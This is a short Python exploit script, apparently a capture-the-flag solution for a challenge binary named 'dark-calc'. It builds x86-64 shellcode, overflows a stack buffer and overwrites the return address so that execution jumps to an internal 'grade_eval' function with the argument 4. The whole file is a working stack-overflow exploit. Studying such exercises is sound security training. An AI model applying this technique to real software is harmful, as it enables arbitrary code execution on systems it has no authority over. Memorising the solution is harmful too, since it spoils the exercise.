#!/usr/bin/env python3
"""payload_dark.py：栈空间执行，往 dark-calc 栈上写一小段机器码并跳过去执行。

dark-calc 启动时把栈放在固定地址 0x721000000000 那块 mmap 里，
而且那块内存是 RWX 的，所以栈上的字节可以当指令跑。
shellcode 干的事：把 rdi 设成 4（grade_eval 要求参数等于 4），
然后跳到 grade_eval。返回地址覆盖成缓冲区本身的固定地址。
"""
import sys
import struct

p64 = lambda x: struct.pack("<Q", x)

GRADE_EVAL = 0x401A87          # grade_eval 的地址
BUF_ADDR = 0x721000800FD0      # input 里 expression 缓冲区的固定地址

# 48 c7 c7 04 00 00 00          mov rdi, 4
# 48 c7 c0 87 1a 40 00          mov rax, 0x401a87
# ff e0                         jmp rax
shellcode = b"\x48\xc7\xc7\x04\x00\x00\x00"
shellcode += b"\x48\xc7\xc0" + struct.pack("<I", GRADE_EVAL)   # mov rax, imm32 形式
shellcode += b"\xff\xe0"

assert len(shellcode) == 16

# 缓冲区 16 字节 + saved rbp 8 字节 = 24，然后放返回地址
payload = shellcode + b"A" * (24 - len(shellcode)) + p64(BUF_ADDR)

sys.stdout.buffer.write(payload)
